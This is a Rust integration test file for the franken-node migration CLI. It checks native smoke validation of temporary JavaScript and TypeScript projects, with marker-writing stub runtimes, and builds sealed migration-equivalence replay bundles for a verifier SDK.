use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};
use std::thread;
use std::time::{Duration, Instant};

use assert_cmd::cargo::CommandCargoExt;
use frankenengine_node::connector::migration_artifact::{
    event_codes, generate_reference_behavioral_conformance_certificate,
    validate_behavioral_conformance_certificate,
    verify_behavioral_conformance_certificate_signature,
};
use frankenengine_node::migration::{
    MigrationCategory, MigrationValidateReport, migration_runtime_smoke_stderr_sha256_hex,
    migration_runtime_smoke_stdout_sha256_hex,
};
use frankenengine_verifier_sdk::{
    MIGRATION_EQUIVALENCE_ARTIFACT_PATH, MIGRATION_EQUIVALENCE_SCHEMA_VERSION, SDK_VERSION,
    VerificationVerdict, bundle, create_verifier_sdk,
};
use serde::Serialize;
use sha2::{Digest, Sha256};
use tempfile::TempDir;
use tree_sitter::{Language, Node, Parser as JsParser};

#[path = "golden/mod.rs"]
mod golden;

#[path = "migrate_rewrite_goldens.rs"]
mod migrate_rewrite_goldens;

// Compile the actual Linux process mechanism in the normal registered test
// target, independently of the library's opt-in inline-test configuration.
#[cfg(target_os = "linux")]
#[path = "../src/migration/smoke_supervisor.rs"]
mod native_smoke_supervisor;

#[cfg(target_os = "linux")]
mod native_project_suite_cli;

fn repo_root() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .and_then(|path| path.parent())
        .expect("workspace root")
        .to_path_buf()
}

// Artifact arguments must be relative to the CLI working directory. Run
// these commands in the private parent of the project, keeping their
// outputs outside both the source checkout and the audited project.
const ROLLBACK_ARG: &str = "rollback/plan.json";
const LOCKSTEP_POLICY: &str = "FRANKEN_NODE_MIGRATION_REQUIRE_LOCKSTEP_VALIDATION";

fn franken_node_command() -> Command {
    Command::cargo_bin("franken-node").expect("franken-node binary")
}

// Smoke is an explicit operator choice. Balanced validation otherwise
// requires a captured test inventory and both reference runtimes.
fn native_smoke_command() -> Command {
    let mut command = franken_node_command();
    command.env(LOCKSTEP_POLICY, "false");
    command
}

fn initialize_native_project(project: &Path, with_state: bool) {
    let home = TempDir::new().expect("private bootstrap home");
    let mut command = franken_node_command();
    command
        .current_dir(project)
        .env_clear()
        .env("HOME", home.path())
        .env("USERPROFILE", home.path())
        .env("XDG_CONFIG_HOME", home.path())
        .args(["init", "--profile", "balanced", "--out-dir", "."]);
    if !with_state {
        command.arg("--no-state");
    }
    let output = command
        .output()
        .expect("initialize the actual native configuration");
    assert!(
        output.status.success(),
        "native bootstrap failed: {}",
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(project.join("franken_node.toml").is_file());
    assert_eq!(project.join(".franken-node").exists(), with_state);
}

#[cfg(all(target_os = "linux", feature = "engine"))]
#[test]
fn npm_hooks_require_opt_in_and_produce_an_ordered_native_receipt() {
    let project = TempDir::new().unwrap();
    initialize_native_project(project.path(), false);
    std::fs::write(
        project.path().join("package-lock.json"),
        r#"{"lockfileVersion":3,"packages":{"":{}}}"#,
    )
    .unwrap();
    for entry in ["before", "main", "after"] {
        std::fs::write(
            project.path().join(format!("{entry}.cjs")),
            format!("console.log('{entry}');\n"),
        )
        .unwrap();
    }
    let mut manifest = serde_json::json!({
        "name":"hook-smoke","version":"1.0.0","engines":{"node":">=22"},
        "scripts":{"smoke":"npm run unit -- 'two words'","preunit":"node before.cjs",
                   "unit":"node main.cjs","postunit":"node after.cjs"}
    });
    let validate = |manifest: &serde_json::Value, opt_in: bool| {
        std::fs::write(project.path().join("package.json"), manifest.to_string()).unwrap();
        let mut command = native_smoke_command();
        command
            .current_dir(project.path())
            .args(["migrate", "validate", ".", "--json"])
            .env_remove("FRANKEN_NODE_ALLOW_DEGRADED_RUNTIME_FALLBACK");
        if opt_in {
            command.arg("--include-npm-script-hooks");
        }
        let output = native_smoke_supervisor::run_command_with_timeout(
            &mut command,
            Duration::from_secs(120),
            Duration::from_secs(1),
        )
        .unwrap();
        (
            output.status.success(),
            parse_json_stdout(&output, "native lifecycle smoke"),
        )
    };
    let (passed, report) = validate(&manifest, false);
    assert!(!passed && report.get("runtime_smoke").is_none(), "{report}");
    let (passed, report) = validate(&manifest, true);
    assert!(passed, "{report}");
    let receipt = &report["runtime_smoke"];
    assert_eq!(
        receipt["schema_version"],
        "franken-node/migrate-validate-runtime-smoke/v2"
    );
    let steps = receipt["steps"].as_array().unwrap();
    assert_eq!(steps.len(), 3);
    for (step, name) in steps.iter().zip(["before", "main", "after"]) {
        assert!(
            step["target"]
                .as_str()
                .unwrap()
                .ends_with(&format!("{name}.cjs")),
            "{step}"
        );
        assert_eq!(step["exit_code"], 0);
        assert_eq!(step["native_receipt_sha256"].as_str().unwrap().len(), 64);
    }
    assert_eq!(steps[0]["arguments"], serde_json::json!([]));
    assert_eq!(steps[1]["arguments"], serde_json::json!(["two words"]));
    assert_eq!(steps[2]["arguments"], serde_json::json!([]));
    manifest["scripts"]["postunit"] = serde_json::json!("echo unsupported");
    let (passed, report) = validate(&manifest, true);
    assert!(!passed && report.get("runtime_smoke").is_none(), "{report}");
    assert!(
        report["checks"].as_array().unwrap().iter().any(|check| {
            check["id"] == "mig-validate-005"
                && check["message"]
                    .as_str()
                    .unwrap()
                    .contains("scripts.postunit")
        }),
        "{report}"
    );
    assert!(!project.path().join(".franken-node").exists());
}

#[cfg(all(target_os = "linux", feature = "engine"))]
#[test]
fn typed_project_smoke_validation_runs_native_manifest_script_and_fallback_entries() {
    for (extension, selector) in [
        ("ts", "main"),
        ("mts", "bin"),
        ("cts", "script"),
        ("tsx", "fallback"),
    ] {
        let project = TempDir::new().expect("typed native project");
        let entry = format!("index.{extension}");
        let source = "const answer: number = 6 * 7; console.log(answer);\n";
        std::fs::write(project.path().join(&entry), source).unwrap();
        let mut manifest = serde_json::json!({
            "name":"typed-native-smoke", "version":"1.0.0", "engines":{"node":">=22"}
        });
        match selector {
            "script" => manifest["scripts"] = serde_json::json!({"smoke":format!("bun {entry}")}),
            "fallback" => {}
            field => manifest[field] = entry.clone().into(),
        }
        std::fs::write(project.path().join("package.json"), manifest.to_string()).unwrap();
        std::fs::write(
            project.path().join("package-lock.json"),
            r#"{"lockfileVersion":3,"packages":{"":{}}}"#,
        )
        .unwrap();
        initialize_native_project(project.path(), false);
        let mut command = native_smoke_command();
        command
            .current_dir(repo_root())
            .args(["migrate", "validate"])
            .arg(project.path())
            .arg("--json")
            .env_remove("FRANKEN_NODE_ALLOW_DEGRADED_RUNTIME_FALLBACK");
        let output = native_smoke_supervisor::run_command_with_timeout(
            &mut command,
            Duration::from_secs(120),
            Duration::from_secs(1),
        )
        .expect("bounded typed native validation");
        let report = parse_json_stdout(&output, "typed native smoke");
        assert!(
            output.status.success(),
            "{extension}/{selector}: {report}; stderr={}",
            String::from_utf8_lossy(&output.stderr)
        );
        assert_eq!(report["status"], "pass", "{report}");
        assert_eq!(report["lockstep_required"], false);
        assert_eq!(report["lockstep_performed"], false);
        assert!(report["runtime_smoke"].is_object());
        assert!(report.get("lockstep_suite").is_none());
        assert!(
            report.get("test_suite").is_none(),
            "must exercise smoke selection: {report}"
        );
        let smoke = report["checks"]
            .as_array()
            .unwrap()
            .iter()
            .find(|check| check["id"] == "mig-validate-005")
            .expect("runtime check");
        assert_eq!(smoke["passed"], true);
        let message = smoke["message"].as_str().unwrap();
        assert!(
            message.contains("runtime=franken-node") && message.contains(&entry),
            "{message}"
        );
        assert_eq!(
            std::fs::read_to_string(project.path().join(&entry)).unwrap(),
            source
        );
        assert!(
            !project.path().join(".franken-node").exists(),
            "smoke must run in the captured copy"
        );
    }
}

#[cfg(all(target_os = "linux", feature = "engine"))]
#[test]
fn native_migration_smoke_preserves_script_arguments_without_changing_process_read_policy() {
    for (script, process_read_allowed) in [
        (
            "bun -- app.ts -- --mode 'test value' '' -- --runtime bun --policy legacy-risky",
            true,
        ),
        (
            "franken-node run --console-only app.ts -- --mode 'test value' '' -- --runtime bun --policy legacy-risky",
            true,
        ),
        (
            "bun app.ts --mode 'test value' '' -- --runtime bun --policy legacy-risky",
            false,
        ),
    ] {
        let project = TempDir::new().unwrap();
        std::fs::write(project.path().join("app.ts"),
            "const expected = ['--mode', 'test value', '', '--', '--runtime', 'bun', '--policy', 'legacy-risky'];\nconst actual = process.argv.slice(2);\nif (JSON.stringify(actual) !== JSON.stringify(expected)) throw new Error('smoke guest arguments changed');\nconsole.log('guest arguments preserved');\n"
        ).unwrap();
        // Loading the library succeeds under either policy. Only the declared
        // smoke invocation checks its arguments and exercises process access.
        std::fs::write(project.path().join("library.js"), "console.log(42);").unwrap();
        std::fs::write(
            project.path().join("package.json"),
            serde_json::json!({
                "name":"native-script-arguments", "version":"1.0.0", "engines":{"node":">=22"},
                "main":"library.js", "scripts":{"smoke":script}
            })
            .to_string(),
        )
        .unwrap();
        std::fs::write(
            project.path().join("package-lock.json"),
            r#"{"lockfileVersion":3,"packages":{"":{}}}"#,
        )
        .unwrap();
        initialize_native_project(project.path(), false);
        let config_path = project.path().join("franken_node.toml");
        let mut config: frankenengine_node::config::Config =
            toml::from_str(&std::fs::read_to_string(&config_path).unwrap()).unwrap();
        config.runtime.allow_process_shape = Some(process_read_allowed);
        let config_bytes = toml::to_string(&config).unwrap();
        std::fs::write(&config_path, &config_bytes).unwrap();
        let mut command = native_smoke_command();
        command
            .current_dir(repo_root())
            .args(["migrate", "validate"])
            .arg(project.path())
            .arg("--json")
            .env_remove("FRANKEN_NODE_ALLOW_DEGRADED_RUNTIME_FALLBACK")
            .env_remove("FRANKEN_NODE_RUNTIME_ALLOW_PROCESS_SHAPE");
        let output = native_smoke_supervisor::run_command_with_timeout(
            &mut command,
            Duration::from_secs(120),
            Duration::from_secs(1),
        )
        .expect("bounded native argv validation");
        let report = parse_json_stdout(&output, "native smoke argv");
        assert_eq!(output.status.success(), process_read_allowed, "{report}");
        assert!(
            report.get("test_suite").is_none(),
            "must exercise smoke: {report}"
        );
        let smoke = report["checks"]
            .as_array()
            .unwrap()
            .iter()
            .find(|check| check["id"] == "mig-validate-005")
            .unwrap();
        assert_eq!(smoke["passed"], process_read_allowed, "{report}");
        let message = smoke["message"].as_str().unwrap();
        assert!(
            message.contains(if process_read_allowed {
                "scripts.smoke"
            } else {
                "native runtime"
            }),
            "{message}"
        );
        assert_eq!(std::fs::read_to_string(&config_path).unwrap(), config_bytes);
        assert!(!project.path().join(".franken-node").exists());
    }
}

#[cfg(all(target_os = "linux", feature = "engine"))]
#[test]
fn typed_native_smoke_failure_and_declaration_only_projects_cannot_pass_validation() {
    for declaration in [false, true] {
        let project = TempDir::new().unwrap();
        let entry = if declaration {
            "index.d.ts"
        } else {
            "index.mts"
        };
        std::fs::write(
            project.path().join(entry),
            "const message: string = 'typed-native-failure'; throw new Error(message);\n",
        )
        .unwrap();
        std::fs::write(
            project.path().join("package.json"),
            serde_json::json!({
                "name":"typed-refusal", "main":entry, "engines":{"node":">=22"}
            })
            .to_string(),
        )
        .unwrap();
        std::fs::write(
            project.path().join("package-lock.json"),
            r#"{"lockfileVersion":3,"packages":{"":{}}}"#,
        )
        .unwrap();
        initialize_native_project(project.path(), false);
        let mut command = native_smoke_command();
        command
            .current_dir(repo_root())
            .args(["migrate", "validate"])
            .arg(project.path())
            .arg("--json");
        let output = native_smoke_supervisor::run_command_with_timeout(
            &mut command,
            Duration::from_secs(120),
            Duration::from_secs(1),
        )
        .expect("bounded typed refusal");
        let report = parse_json_stdout(&output, "typed refusal");
        assert!(!output.status.success(), "{report}");
        assert_eq!(report["status"], "fail");
        let smoke = report["checks"]
            .as_array()
            .unwrap()
            .iter()
            .find(|check| check["id"] == "mig-validate-005")
            .unwrap();
        assert_eq!(smoke["passed"], false);
        let message = smoke["message"].as_str().unwrap();
        assert!(
            message.contains(if declaration {
                "no runnable JavaScript/TypeScript"
            } else {
                "native runtime"
            }),
            "{message}"
        );
        assert!(!project.path().join(".franken-node").exists());
    }
}

#[cfg(unix)]
mod native_smoke_admission_regressions {
    use super::*;
    use std::os::unix::fs::PermissionsExt;

    struct Fixture {
        root: TempDir,
        project: PathBuf,
        marker: PathBuf,
        path: String,
    }

    impl Fixture {
        fn new(source: &str) -> Self {
            let root = TempDir::new().expect("native smoke fixture");
            let project = root.path().join("project");
            let bin = root.path().join("bin");
            let marker = root.path().join("reference-was-executed");
            std::fs::create_dir_all(&project).expect("project directory");
            std::fs::create_dir_all(&bin).expect("reference directory");
            std::fs::write(project.join("index.js"), source).expect("entrypoint");
            std::fs::write(
                project.join("package-lock.json"),
                "{\"lockfileVersion\":3,\"packages\":{\"\":{}}}\n",
            )
            .expect("lockfile");
            std::fs::write(
                project.join("package.json"),
                r#"{"name":"native-smoke","version":"1.0.0","main":"index.js","engines":{"node":">=20 <23"}}"#,
            )
            .expect("manifest");
            // Planted negative: reference success must not replace a failed
            // product. These stubs never pretend to be a native runtime.
            for name in ["node", "bun"] {
                let binary = bin.join(name);
                std::fs::write(
                    &binary,
                    "#!/bin/sh\nprintf '%s\\n' \"$0\" >> \"$FN_TEST_REFERENCE_MARKER\"\nexit 0\n",
                )
                .expect("reference stub");
                std::fs::set_permissions(&binary, std::fs::Permissions::from_mode(0o755))
                    .expect("executable reference stub");
            }
            let path = format!(
                "{}:{}",
                bin.display(),
                std::env::var("PATH").unwrap_or_default()
            );
            Self {
                root,
                project,
                marker,
                path,
            }
        }

        fn environment(&self) -> [(&'static str, String); 4] {
            [
                ("PATH", self.path.clone()),
                (LOCKSTEP_POLICY, "false".to_owned()),
                (
                    "FN_TEST_REFERENCE_MARKER",
                    self.marker.to_string_lossy().into_owned(),
                ),
                (
                    "FRANKEN_NODE_ALLOW_DEGRADED_RUNTIME_FALLBACK",
                    "1".to_string(),
                ),
            ]
        }
    }

    fn assert_native_failure(report: &serde_json::Value) {
        assert_eq!(report["status"], "fail", "{report}");
        assert_eq!(report["lockstep_required"], false);
        assert!(report.get("runtime_smoke").is_none());
        assert!(report.get("test_suite").is_none());
        assert!(report.get("lockstep_suite").is_none());
        let checks = report["checks"].as_array().expect("validation checks");
        for id in [
            "mig-validate-001",
            "mig-validate-002",
            "mig-validate-003",
            "mig-validate-004",
        ] {
            let check = checks
                .iter()
                .find(|check| check["id"] == id)
                .expect("static check");
            assert_eq!(
                check["passed"], true,
                "must reach native execution: {check}"
            );
        }
        let smoke = checks
            .iter()
            .find(|check| check["id"] == "mig-validate-005")
            .expect("runtime check");
        assert_eq!(smoke["passed"], false);
        assert!(
            smoke["message"]
                .as_str()
                .expect("smoke message")
                .contains("native runtime")
        );
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn uninitialized_native_failure_preserves_the_structured_admission_reason() {
        let fixture = Fixture::new("console.log('must-not-run');\n");
        let home = fixture.root.path().join("private-home");
        std::fs::create_dir(&home).expect("isolated home");
        std::fs::write(fixture.project.join("franken_node.toml"), "[trust]\n")
            .expect("explicitly uninitialized trust configuration");
        for json_output in [false, true] {
            let mut command = franken_node_command();
            command
                .current_dir(repo_root())
                .env_clear()
                .envs(fixture.environment())
                .env("HOME", &home)
                .env("XDG_CONFIG_HOME", &home)
                .args(["migrate", "validate"])
                .arg(&fixture.project);
            if json_output {
                command.arg("--json");
            }
            let output = native_smoke_supervisor::run_command_with_timeout(
                &mut command,
                Duration::from_secs(30),
                Duration::from_secs(1),
            )
            .expect("bounded actual migration CLI");
            assert_eq!(output.status.code(), Some(1));
            let message = if json_output {
                let report = parse_json_stdout(&output, "uninitialized native admission");
                assert_native_failure(&report);
                report["checks"]
                    .as_array()
                    .expect("validation checks")
                    .iter()
                    .find(|check| check["id"] == "mig-validate-005")
                    .expect("native smoke check")["message"]
                    .as_str()
                    .expect("native failure reason")
                    .to_owned()
            } else {
                let text = String::from_utf8(output.stdout).expect("human migration report");
                assert!(text.contains("status: FAIL"), "{text}");
                text
            };
            assert!(
                message.contains("trust.registry_signing_key must be configured"),
                "structured native admission reason was lost: {message}"
            );
            assert!(!message.contains("must-not-run"));
            assert!(!fixture.marker.exists(), "no successful reference fallback");
        }
    }

    #[test]
    fn native_failure_cannot_be_replaced_by_successful_references() {
        let fixture = Fixture::new("const = ;\n");
        initialize_native_project(&fixture.project, false);
        let project = fixture.project.to_string_lossy().into_owned();
        let output = run_cli_with_wall_timeout(
            &["migrate", "validate", &project, "--json"],
            Duration::from_secs(30),
            &fixture.environment(),
        );
        assert!(!output.status.success());
        let report: serde_json::Value =
            serde_json::from_slice(&output.stdout).expect("native validation JSON");
        assert_native_failure(&report);
        assert!(
            !fixture.marker.exists(),
            "reference code must never execute"
        );
    }

    #[test]
    fn native_report_keeps_rollout_blocked_after_native_failure() {
        let fixture = Fixture::new("const = ;\n");
        initialize_native_project(&fixture.project, false);
        let project = fixture.project.to_string_lossy().into_owned();
        let output = run_cli_with_wall_timeout(
            &["migrate-report", &project, "--format", "json"],
            Duration::from_secs(30),
            &fixture.environment(),
        );
        let report: serde_json::Value =
            serde_json::from_slice(&output.stdout).expect("native migration report JSON");
        assert_native_failure(&report["validation"]);
        assert_eq!(report["executive_summary"]["go_no_go"], "no_go");
        let rollout = report["rollout_plan"]["phases"]
            .as_array()
            .expect("rollout phases")
            .iter()
            .find(|phase| phase["name"] == "rollout")
            .expect("rollout phase");
        assert_eq!(rollout["status"], "blocked");
        assert!(
            !fixture.marker.exists(),
            "report must not try reference fallbacks"
        );
    }

    #[test]
    #[cfg(feature = "engine")]
    fn renamed_native_binary_validates_itself_not_a_reference() {
        let fixture = Fixture::new("console.log('native-smoke-ok');\n");
        initialize_native_project(&fixture.project, false);
        let renamed = fixture.root.path().join("renamed runtime");
        let original = franken_node_command();
        std::fs::copy(Path::new(original.get_program()), &renamed).expect("copy native binary");
        let output = Command::new(&renamed)
            .current_dir(repo_root())
            .args(["migrate", "validate"])
            .arg(&fixture.project)
            .arg("--json")
            .envs(fixture.environment())
            .output()
            .expect("renamed native validation");
        assert!(
            output.status.success(),
            "{}",
            String::from_utf8_lossy(&output.stdout)
        );
        let report: serde_json::Value =
            serde_json::from_slice(&output.stdout).expect("renamed validation JSON");
        assert_eq!(report["status"], "pass");
        let smoke = report["checks"]
            .as_array()
            .expect("checks")
            .iter()
            .find(|check| check["id"] == "mig-validate-005")
            .expect("native smoke");
        assert!(
            smoke["message"]
                .as_str()
                .expect("message")
                .contains("runtime=franken-node")
        );
        assert!(!fixture.marker.exists());
    }
}

fn fail_test(message: String) -> ! {
    std::panic::panic_any(message)
}

fn fail_command(action: &str, args: &[&str], err: std::io::Error) -> ! {
    fail_test(format!("{action} `{}`: {err}", args.join(" ")))
}

fn run_cli(args: &[&str]) -> Output {
    run_cli_in_dir(args, &repo_root())
}

fn run_cli_in_dir(args: &[&str], current_dir: &Path) -> Output {
    let mut command = franken_node_command();
    command
        .current_dir(current_dir)
        .args(args)
        .output()
        .unwrap_or_else(|err| fail_command("failed running", args, err))
}

fn run_cli_with_wall_timeout(args: &[&str], timeout: Duration, envs: &[(&str, String)]) -> Output {
    let mut command = franken_node_command();
    let mut child = command
        .current_dir(repo_root())
        .args(args)
        .envs(envs.iter().map(|(key, value)| (*key, value)))
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap_or_else(|err| fail_command("failed spawning", args, err));
    let started = Instant::now();

    loop {
        if child
            .try_wait()
            .unwrap_or_else(|err| fail_command("failed polling", args, err))
            .is_some()
        {
            return child
                .wait_with_output()
                .unwrap_or_else(|err| fail_command("failed collecting", args, err));
        }
        if started.elapsed() >= timeout {
            let _ = child.kill();
            let _ = child.wait();
            fail_test(format!(
                "`{}` exceeded external test timeout of {}ms",
                args.join(" "),
                timeout.as_millis()
            ));
        }
        thread::sleep(Duration::from_millis(25));
    }
}

fn len_prefixed_digest_update(hasher: &mut Sha256, bytes: &[u8]) {
    hasher.update(u64::try_from(bytes.len()).unwrap_or(u64::MAX).to_le_bytes());
    hasher.update(bytes);
}

const SDK_MIGRATION_SOURCE_HASH_DOMAIN: &[u8] = b"frankenengine-verifier-sdk:migration-source:v1:";
const SDK_MIGRATION_AST_HASH_DOMAIN: &[u8] = b"frankenengine-verifier-sdk:migration-js-ast:v1:";
const SDK_MIGRATION_LOCKSTEP_VERDICT_HASH_DOMAIN: &[u8] =
    b"frankenengine-verifier-sdk:migration-lockstep-verdict:v1:";

#[derive(Debug, Clone, Serialize)]
struct E2eMigrationSourceSnapshot {
    path: String,
    source_hash: String,
    ast_hash: String,
    source_text: String,
}

#[derive(Debug, Clone, Serialize)]
struct E2eMigrationPreconditionProof {
    rule_id: String,
    source_contains: Vec<String>,
    source_not_contains: Vec<String>,
    target_contains: Vec<String>,
    target_not_contains: Vec<String>,
    passed: bool,
}

#[derive(Debug, Clone, Serialize)]
struct E2eMigrationLockstepWitness {
    lockstep_oracle_id: String,
    fixture_corpus_digest: String,
    proptest_seed: String,
    fixture_cases: u64,
    proptest_cases: u64,
    effect_receipt_equivalence_cases: u64,
    effect_receipt_ids: Vec<String>,
    divergence_count: u64,
    verdict: String,
    lockstep_verdict_hash: String,
}

#[derive(Debug, Clone, Serialize)]
struct E2eMigrationEquivalenceCapsule {
    schema_version: String,
    rule_id: String,
    source: E2eMigrationSourceSnapshot,
    target: E2eMigrationSourceSnapshot,
    precondition: E2eMigrationPreconditionProof,
    lockstep_witness: E2eMigrationLockstepWitness,
}

fn push_sdk_length_prefixed(payload: &mut Vec<u8>, bytes: &[u8]) {
    payload.extend_from_slice(&u64::try_from(bytes.len()).unwrap_or(u64::MAX).to_le_bytes());
    payload.extend_from_slice(bytes);
}

fn sdk_migration_source_hash(source_text: &str) -> String {
    let mut payload = Vec::new();
    push_sdk_length_prefixed(&mut payload, SDK_MIGRATION_SOURCE_HASH_DOMAIN);
    push_sdk_length_prefixed(&mut payload, source_text.as_bytes());
    hex::encode(Sha256::digest(&payload))
}

fn push_sdk_js_ast_node(payload: &mut Vec<u8>, node: Node<'_>) {
    push_sdk_length_prefixed(payload, node.kind().as_bytes());
    payload.push(u8::from(node.is_named()));
    payload.extend_from_slice(
        &u64::try_from(node.start_byte())
            .unwrap_or(u64::MAX)
            .to_le_bytes(),
    );
    payload.extend_from_slice(
        &u64::try_from(node.end_byte())
            .unwrap_or(u64::MAX)
            .to_le_bytes(),
    );
    payload.extend_from_slice(
        &u64::try_from(node.child_count())
            .unwrap_or(u64::MAX)
            .to_le_bytes(),
    );
    payload.extend_from_slice(
        &u64::try_from(node.named_child_count())
            .unwrap_or(u64::MAX)
            .to_le_bytes(),
    );
    for index in 0..node.child_count() {
        let Ok(child_index) = u32::try_from(index) else {
            continue;
        };
        if let Some(child) = node.child(child_index) {
            push_sdk_js_ast_node(payload, child);
        }
    }
}

fn sdk_js_ast_hash(source_text: &str) -> String {
    let mut parser = JsParser::new();
    let language: Language = tree_sitter_javascript::LANGUAGE.into();
    parser
        .set_language(&language)
        .expect("JavaScript parser must be available");
    let tree = parser
        .parse(source_text, None)
        .expect("JavaScript parser must produce a syntax tree");
    assert!(
        !tree.root_node().has_error(),
        "test JavaScript fixture must parse without syntax errors"
    );

    let mut payload = Vec::new();
    push_sdk_length_prefixed(&mut payload, SDK_MIGRATION_AST_HASH_DOMAIN);
    push_sdk_js_ast_node(&mut payload, tree.root_node());
    hex::encode(Sha256::digest(&payload))
}

fn sdk_migration_lockstep_verdict_hash(capsule: &E2eMigrationEquivalenceCapsule) -> String {
    let witness = &capsule.lockstep_witness;
    let canonical = serde_json::json!({
        "schema_version": &capsule.schema_version,
        "rule_id": &capsule.rule_id,
        "source_hash": &capsule.source.source_hash,
        "target_hash": &capsule.target.source_hash,
        "source_ast_hash": &capsule.source.ast_hash,
        "target_ast_hash": &capsule.target.ast_hash,
        "precondition_passed": capsule.precondition.passed,
        "lockstep_oracle_id": &witness.lockstep_oracle_id,
        "fixture_corpus_digest": &witness.fixture_corpus_digest,
        "proptest_seed": &witness.proptest_seed,
        "fixture_cases": witness.fixture_cases,
        "proptest_cases": witness.proptest_cases,
        "effect_receipt_equivalence_cases": witness.effect_receipt_equivalence_cases,
        "effect_receipt_ids": &witness.effect_receipt_ids,
        "divergence_count": witness.divergence_count,
        "verdict": &witness.verdict,
    });
    let canonical_bytes =
        serde_json::to_vec(&canonical).expect("lockstep verdict JSON should serialize");
    let mut payload = Vec::new();
    push_sdk_length_prefixed(&mut payload, SDK_MIGRATION_LOCKSTEP_VERDICT_HASH_DOMAIN);
    push_sdk_length_prefixed(&mut payload, &canonical_bytes);
    hex::encode(Sha256::digest(&payload))
}

fn e2e_migration_equivalence_capsule(
    path: &str,
    source_text: &str,
    target_text: &str,
) -> E2eMigrationEquivalenceCapsule {
    let certificate = generate_reference_behavioral_conformance_certificate();
    let mut capsule = E2eMigrationEquivalenceCapsule {
        schema_version: MIGRATION_EQUIVALENCE_SCHEMA_VERSION.to_string(),
        rule_id: certificate.rule_id.clone(),
        source: E2eMigrationSourceSnapshot {
            path: path.to_string(),
            source_hash: sdk_migration_source_hash(source_text),
            ast_hash: sdk_js_ast_hash(source_text),
            source_text: source_text.to_string(),
        },
        target: E2eMigrationSourceSnapshot {
            path: path.to_string(),
            source_hash: sdk_migration_source_hash(target_text),
            ast_hash: sdk_js_ast_hash(target_text),
            source_text: target_text.to_string(),
        },
        precondition: E2eMigrationPreconditionProof {
            rule_id: certificate.rule_id.clone(),
            source_contains: vec!["require(\"fs\")".to_string()],
            source_not_contains: vec!["import fs from \"node:fs\"".to_string()],
            target_contains: vec![
                "import fs from \"node:fs\"".to_string(),
                "console.log".to_string(),
            ],
            target_not_contains: vec!["require(\"fs\")".to_string()],
            passed: true,
        },
        lockstep_witness: E2eMigrationLockstepWitness {
            lockstep_oracle_id: certificate.differential_witness.lockstep_oracle_id,
            fixture_corpus_digest: certificate.differential_witness.fixture_corpus_digest,
            proptest_seed: certificate.differential_witness.proptest_seed,
            fixture_cases: certificate.differential_witness.fixture_cases,
            proptest_cases: certificate.differential_witness.proptest_cases,
            effect_receipt_equivalence_cases: certificate
                .differential_witness
                .effect_receipt_equivalence_cases,
            effect_receipt_ids: vec!["evt-effect-1".to_string()],
            divergence_count: certificate.differential_witness.divergence_count,
            verdict: "pass".to_string(),
            lockstep_verdict_hash: String::new(),
        },
    };
    capsule.lockstep_witness.lockstep_verdict_hash = sdk_migration_lockstep_verdict_hash(&capsule);
    capsule
}

fn make_sdk_migration_equivalence_bundle(capsule: &E2eMigrationEquivalenceCapsule) -> Vec<u8> {
    let replay_artifact_bytes = b"migration-rewrite-e2e-replay-witness";
    let replay_artifact_path = "artifacts/replay.json".to_string();
    let capsule_artifact_bytes =
        serde_json::to_vec(capsule).expect("migration equivalence capsule serializes");
    let replay_payload_length =
        u64::try_from(replay_artifact_bytes.len()).expect("replay artifact length should fit u64");
    let capsule_payload_length = u64::try_from(capsule_artifact_bytes.len())
        .expect("capsule artifact length should fit u64");

    let mut artifacts = BTreeMap::new();
    artifacts.insert(
        replay_artifact_path.clone(),
        bundle::BundleArtifact {
            media_type: "application/json".to_string(),
            digest: bundle::hash(replay_artifact_bytes),
            bytes_hex: hex::encode(replay_artifact_bytes),
        },
    );
    artifacts.insert(
        MIGRATION_EQUIVALENCE_ARTIFACT_PATH.to_string(),
        bundle::BundleArtifact {
            media_type: "application/vnd.franken-node.migration-equivalence+json".to_string(),
            digest: bundle::hash(&capsule_artifact_bytes),
            bytes_hex: hex::encode(&capsule_artifact_bytes),
        },
    );

    let mut replay_bundle = bundle::ReplayBundle {
        header: bundle::BundleHeader {
            hash_algorithm: bundle::REPLAY_BUNDLE_HASH_ALGORITHM.to_string(),
            payload_length_bytes: replay_payload_length.saturating_add(capsule_payload_length),
            chunk_count: 2,
        },
        schema_version: bundle::REPLAY_BUNDLE_SCHEMA_VERSION.to_string(),
        sdk_version: SDK_VERSION.to_string(),
        bundle_id: "bundle-migcert-rewrite-e2e".to_string(),
        incident_id: "incident-migcert-rewrite-e2e".to_string(),
        created_at: "2026-06-15T00:00:00Z".to_string(),
        policy_version: "policy.migration-cert.v1".to_string(),
        verifier_identity: "verifier://migration-e2e".to_string(),
        timeline: vec![
            bundle::TimelineEvent {
                sequence_number: 1,
                event_id: "evt-start".to_string(),
                timestamp: "2026-06-15T00:00:01Z".to_string(),
                event_type: "verification.started".to_string(),
                payload: serde_json::json!({"phase": "migration_rewrite_equivalence"}),
                state_snapshot: serde_json::json!({"step": 1}),
                causal_parent: None,
                policy_version: "policy.migration-cert.v1".to_string(),
            },
            bundle::TimelineEvent {
                sequence_number: 2,
                event_id: "evt-effect-1".to_string(),
                timestamp: "2026-06-15T00:00:02Z".to_string(),
                event_type: bundle::EFFECT_RECEIPT_EVENT_TYPE.to_string(),
                payload: serde_json::json!({"effect": "migrate_rewrite", "result": "equivalent"}),
                state_snapshot: serde_json::json!({"step": 2}),
                causal_parent: Some(1),
                policy_version: "policy.migration-cert.v1".to_string(),
            },
        ],
        initial_state_snapshot: serde_json::json!({"migration_certificate": true}),
        evidence_refs: vec!["evidence://migration-cert/rewrite-e2e".to_string()],
        artifacts,
        chunks: vec![
            bundle::BundleChunk {
                chunk_index: 0,
                total_chunks: 2,
                artifact_path: replay_artifact_path,
                payload_length_bytes: replay_payload_length,
                payload_digest: bundle::hash(replay_artifact_bytes),
            },
            bundle::BundleChunk {
                chunk_index: 1,
                total_chunks: 2,
                artifact_path: MIGRATION_EQUIVALENCE_ARTIFACT_PATH.to_string(),
                payload_length_bytes: capsule_payload_length,
                payload_digest: bundle::hash(&capsule_artifact_bytes),
            },
        ],
        metadata: BTreeMap::from([(
            "artifact_kind".to_string(),
            "migration_equivalence".to_string(),
        )]),
        integrity_hash: String::new(),
    };
    bundle::seal(&mut replay_bundle).expect("migration equivalence bundle seals");
    bundle::serialize(&replay_bundle).expect("migration equivalence bundle serializes")
}

